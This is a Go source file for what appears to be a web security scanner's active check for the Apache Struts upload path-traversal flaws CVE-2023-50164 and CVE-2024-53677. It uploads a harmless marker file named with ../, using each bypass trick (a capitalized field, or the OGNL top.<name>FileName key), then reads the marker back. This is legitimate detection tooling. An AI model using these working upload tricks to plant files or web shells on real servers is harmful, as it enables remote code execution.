package apps

import (
	"bytes"
	"context"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"path"
	"strings"
	"unicode"
	"unicode/utf8"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(StrutsUpload{}) }

const (
	ruleStrutsS2066 = "app.struts.cve-2023-50164"
	ruleStrutsS2067 = "app.struts.cve-2024-53677"
)

// strutsUploadTricks are the two ways a Struts upload's file name takes a
// path: S2-066 (CVE-2023-50164, to 2.5.32 and 6.3.0.1) sends the file
// under the input's name capitalized, so the <name>FileName field sent
// alongside, holding ../, isn't replaced by the file's base name; S2-067
// (CVE-2024-53677, every release of the old upload interceptor, 6.4.0
// included) sets the name through the OGNL key top.<name>FileName.
var strutsUploadTricks = []struct {
	rule, name       string
	fileField, name2 func(input string) string
}{
	{ruleStrutsS2066, "S2-066", capitalize, func(in string) string { return in + "FileName" }},
	{ruleStrutsS2067, "S2-067", func(in string) string { return in }, func(in string) string { return "top." + in + "FileName" }},
}

// strutsActionPath reports whether p is a Struts action's (.action or .do,
// before any ;jsessionid= Tomcat adds).
func strutsActionPath(p string) bool {
	p, _, _ = strings.Cut(p, ";")
	return strings.HasSuffix(p, ".action") || strings.HasSuffix(p, ".do")
}

func capitalize(s string) string {
	r, n := utf8.DecodeRuneInString(s)
	return string(unicode.ToUpper(r)) + s[n:]
}

// StrutsUpload checks Apache Struts 2 file uploads for S2-066
// (CVE-2023-50164) and S2-067 (CVE-2024-53677): the upload interceptor
// lets the request set the saved file's name, ../ included, so anyone
// writes a JSP outside the upload directory and runs code (S2-067
// exploited widely).
//
// For the site's multipart forms that post to a .action or .do with a
// file input, it uploads a text file holding a random marker with each
// trick, named ../yw<random>.txt, and asks for it in the form action's
// directory and at the root: the marker served is the finding. The file
// stays (it runs nothing), so it runs at --level intrusive. Validated on
// 2.5.32, 2.5.33 and 6.4.0 (still S2-067 with the old interceptor) in
// test/labs/struts-upload.
type StrutsUpload struct{}

func (StrutsUpload) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.struts-upload",
		Name: "Apache Struts upload path traversal (S2-066, S2-067)",
		Description: "On Struts upload forms, uploads a marker file named ../yw<random>.txt with S2-066's capitalized " +
			"field and S2-067's top.<name>FileName, and reads it outside the upload directory. The text file stays.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "struts", "java", "upload", "traversal", "rce"},
		Rules:         []string{ruleStrutsS2066, ruleStrutsS2067},
	}
}

func (StrutsUpload) Run(ctx context.Context, env *engine.Env) error {
	seen := map[string]bool{}
	for _, f := range engine.Slice(env.KB, facts.Forms) {
		a := f.Form.Action
		if a == nil || !strings.EqualFold(a.Host, env.Target.Host) || !strings.EqualFold(strings.TrimSpace(f.Form.Enctype), "multipart/form-data") ||
			!strutsActionPath(a.Path) {
			continue
		}
		input := ""
		for _, fld := range f.Form.Fields {
			if fld.Type == "file" && fld.Name != "" {
				input = fld.Name
				break
			}
		}
		key, _, _ := strings.Cut(a.Path, ";")
		if input == "" || seen[key+" "+input] || len(seen) >= 3 {
			continue
		}
		seen[key+" "+input] = true
		others := inject.Fill(f.Form.Fields)
		others.Del(input)
		for _, t := range strutsUploadTricks {
			if err := ctx.Err(); err != nil {
				return err
			}
			strutsUploadTry(ctx, env, a, others, t.rule, t.name, t.fileField(input), t.name2(input))
		}
	}
	return nil
}

// strutsUploadTry uploads a marker with one trick and looks for it.
func strutsUploadTry(ctx context.Context, env *engine.Env, action *url.URL, others url.Values, rule, trick, fileField, nameField string) {
	name := "yw" + strings.ToLower(inject.Letters(10)) + ".txt"
	marker := "yawast-" + strings.ToLower(inject.Letters(16))
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", `form-data; name="`+fileField+`"; filename="yawast.txt"`)
	h.Set("Content-Type", "text/plain")
	part, err := mw.CreatePart(h)
	if err != nil {
		return
	}
	_, _ = part.Write([]byte(marker))
	_ = mw.WriteField(nameField, "../"+name)
	for k, vs := range others {
		for _, v := range vs {
			_ = mw.WriteField(k, v)
		}
	}
	_ = mw.Close()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, action.String(), &body)
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	up, err := env.HTTP.Do(req)
	if err != nil {
		return
	}
	actionPath, _, _ := strings.Cut(action.Path, ";")
	dirs := []string{path.Dir(actionPath), "/"}
	for _, d := range dirs {
		u := action.ResolveReference(&url.URL{Path: path.Join(d, name)}).String()
		ex, err := env.HTTP.Get(ctx, u)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !strings.Contains(string(ex.Body), marker) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = fileField + " (the file), " + nameField + "=../" + name
		ev.Highlight = marker
		ev.Related = append(ev.Related, up.Exchange("The upload ("+trick+")"))
		ev.Data = map[string]string{"file": u + " (left in place)", "trick": trick,
			"shown": "a file uploaded with its name set to ../" + name + " (" + trick + ": " + nameField + ") was served " +
				"outside the upload directory: anyone writes files where the server runs them"}
		env.Emit(finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: action.String(), Method: http.MethodPost, Parameter: nameField, ParameterIn: "body-multipart"},
			Evidence: ev})
		return
	}
}
